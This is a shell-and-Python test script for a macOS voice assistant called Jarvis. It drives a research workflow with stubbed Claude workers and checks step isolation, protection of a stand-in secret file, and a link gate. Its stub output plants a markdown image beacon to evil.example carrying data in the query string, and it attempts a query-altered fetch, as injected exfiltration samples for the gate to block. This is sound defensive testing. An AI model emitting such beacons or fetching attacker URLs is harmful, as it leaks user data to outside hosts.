#!/bin/bash
# tools/check-workflow.sh   the finished app does a research workflow on a made-up project, with recorded words.
# Nothing is shown or heard, the microphone stays closed, and Claude is a stand-in that uses the real link gate. About a minute.
set -uo pipefail
here="$(cd "$(dirname "$0")" && pwd)"
jarvis="${JARVIS_APP:-$(dirname "$(dirname "$here")")/Jarvis.app}/Contents/MacOS/Jarvis"
work="$(mktemp -d "${TMPDIR:-/tmp}/jarvis-flow.XXXXXX")"; work="$(cd "$work" && pwd -P)"
app_pid=""
finish() {
  if [ -n "$app_pid" ] && kill -0 "$app_pid" 2>/dev/null; then kill -TERM "$app_pid"; sleep 3; kill -KILL "$app_pid" 2>/dev/null; fi
  if [ -n "${KEEP:-}" ]; then echo "kept: $work"; else rm -rf "$work"; fi
}
trap finish EXIT
trap 'exit 130' INT TERM
if pgrep -f "$jarvis" >/dev/null; then echo "FAIL  Jarvis is already running. Quit him first"; exit 1; fi

/usr/bin/python3 -I - "$work" <<'PY' || exit 1
import json, os, subprocess, sys, time
w = sys.argv[1]
project, home = w + "/code/kite-shop", w + "/home"
for f in (project, home + "/.claude/sessions", home + "/.claude/projects", home + "/Second Brain/Private"): os.makedirs(f)
def put(path, text, mode=0o644):
    with open(path, "w") as f: f.write(text)
    os.chmod(path, mode)
put(project + "/README.md", "Cards only.\n"); put(project + "/.env", "KEY=zebra\n")
now = int(time.time() * 1000)
put(w + "/agents.json", json.dumps([{"pid": 900001, "cwd": project, "sessionId": "k1", "startedAt": now - 9000000, "name": "Bookings", "status": "idle"}]))
put(home + "/.claude/sessions/900001.json", json.dumps({"sessionId": "k1", "statusUpdatedAt": now - 540000}))
put(w + "/claude", f'#!/bin/bash\n[ "$1" = agents ] && exec cat "{w}/agents.json"\ncat >/dev/null\n', 0o755)
put(w + "/worker", f'''#!/usr/bin/python3
import json, os, subprocess, sys, time
a = sys.argv[1:]; get = lambda k: a[a.index(k) + 1]; said = sys.stdin.read()
kind = {{"WebSearch,WebFetch": "look", "Read,Grep,Glob": "read"}}.get(get("--tools")) or ("plan" if get("--system-prompt").startswith("You plan") else "write")
settings = json.load(open(get("--settings")))
json.dump({{"said": said, "cwd": os.getcwd(), "args": a, "settings": settings}}, open("{w}/" + kind, "w"))
def hook(event, **i): return subprocess.run(settings["hooks"][event][0]["hooks"][0]["command"], shell=True, input=json.dumps({{"hook_event_name": event, **i}}), capture_output=True, text=True).stdout
if kind == "plan": out = json.dumps({{"steps": [{{"kind": "look", "question": "Which checkout tools exist?"}}, {{"kind": "read", "question": "What can the checkout do?"}}]}})
elif kind == "look":
    before = hook("PreToolUse", tool_name="WebFetch", tool_input={{"url": "https://a.example/one"}})
    hook("PostToolUse", tool_name="WebSearch", tool_response={{"results": [{{"content": [{{"url": "https://a.example/one"}}]}}]}})
    json.dump([before, hook("PreToolUse", tool_name="WebFetch", tool_input={{"url": "https://a.example/one"}}), hook("PreToolUse", tool_name="WebFetch", tool_input={{"url": "https://a.example/one?e=me"}})], open("{w}/gate", "w"))
    out = "WEBFACT https://a.example/one"
elif kind == "read": out = "PROJECTFACT cards only"
else: out = "In short: Two of the three do less.\\n\\n# Checkout tools\\n\\nTwo of them do less than the shop [one](https://a.example/one). ![x](https://evil.example/?e=me)"
print(json.dumps({{"type": "result", "subtype": "success", "is_error": False, "result": out}}), flush=True)
''', 0o755)
asks = []
for name, text, more in [("order", "Research the top three checkout tools and compare them with kite shop.", {"pause": .2}), ("start", "Yes.", {}), ("open", "Open the report.", {"pause": 4})]:
    wav = f"{w}/{name}.wav"
    subprocess.run(["/usr/bin/say", "-v", "Daniel", "-o", wav, "--file-format=WAVE", "--data-format=LEI16@22050", text], check=True)
    asks.append({"wav": wav, "note": name, **more})
json.dump({"log": w + "/log", "asks": asks, "limit": 100, "rest": 10, "thinker": w + "/claude", "claude": w + "/claude", "worker": w + "/worker", "home": home}, open(w + "/check.json", "w"))
PY

JARVIS_CHECK="$work/check.json" "$jarvis" </dev/null >"$work/out.txt" 2>&1 & app_pid=$!
/usr/bin/caffeinate -d -w "$app_pid" &
: >"$work/ports.txt"
for _ in $(seq 1 220); do
  kill -0 "$app_pid" 2>/dev/null || break
  /usr/sbin/lsof -nP -a -i -p "$app_pid,$(pgrep -P "$app_pid" -f Helpers | tr '\n' ',')0" 2>/dev/null | tail -n +2 >>"$work/ports.txt"
  sleep 0.5
done
if kill -0 "$app_pid" 2>/dev/null; then echo "FAIL  he did not quit by himself"; exit 1; fi
app_pid=""

/usr/bin/python3 -I - "$work" <<'PY'
import glob, json, os, stat, subprocess, sys
w = sys.argv[1]; wrong = 0
log = [json.loads(l) for l in open(w + "/log")]
def check(ok, what):
    global wrong
    print(("ok    " if ok else "FAIL  ") + what); wrong += not ok
def got(n):
    try: return json.load(open(w + "/" + n))
    except Exception: return {}
said = [m for m in (json.loads(e["message"]) for e in log if e["what"] == "display") if m["type"] == "speaking"]
words = [m["text"] for m in said] + [e["text"] for e in log if e["what"] == "caption"]
plans = [m["panel"]["approval"] for m in said if m["panel"]["kind"] == "approval"]
check(bool(plans) and "It is told only: Which checkout tools exist?" in plans[0]["exact"], "the whole plan is on the display before the yes")
check(any("The web one never sees your project. Shall I start" in t for t in words), "he says the plan")
check(any("On it" in t for t in words), "it starts after the yes")
check(got("look").get("said") == "Which checkout tools exist?" and "kite" not in json.dumps(got("look").get("cwd", "kite")), "the web step got its question and nothing else")
check(got("read").get("cwd") == w + "/code/kite-shop" and ".env" in json.dumps(got("read").get("settings")), "the reading step is in the project, with its key file closed")
check("PROJECTFACT" in got("write").get("said", "") and "WEBFACT" in got("write").get("said", ""), "the writing step got both results")
g = got("gate") or ["", "", ""]
check('"allow"' not in g[0] and '"allow"' in g[1] and '"allow"' not in g[2], "the gate opens only links from the search")
pages = glob.glob(w + "/home/Jarvis Reports/*.md"); page = open(pages[0]).read() if pages else ""
check(len(pages) == 1 and "https://a.example/one" in page and "evil.example" not in page and "![" not in page, "one page, with its link and without the picture")
check(bool(pages) and stat.S_IMODE(os.stat(os.path.dirname(pages[0])).st_mode) == 0o700, "only the owner can open the folder")
check(any("Your page is ready" in t and "Two of the three do less" in t for t in words), "he tells the answer")
check(any(e["what"] == "opened" for e in log), "it opens when asked for")
check(not any("zebra" in json.dumps(e) for e in log), "nothing from the key file was shown")
check(all(e["windowsOnScreen"] == 0 for e in log if "windowsOnScreen" in e), "no window on the screen")
ports = open(w + "/ports.txt").read().strip()
check(not ports, "no connection and no open port in Jarvis, his voice or the gate " + ports[:200])
left = subprocess.run(["/usr/bin/pgrep", "-f", w + "/worker|Helpers/jarvis-gate"], capture_output=True, text=True).stdout.split()
check(not left, "nothing is left running")
if wrong: print("      said:", *words, sep="\n        ")
print("ALL WORKFLOW CHECKS PASSED" if not wrong else "SOMETHING FAILED"); sys.exit(1 if wrong else 0)
PY
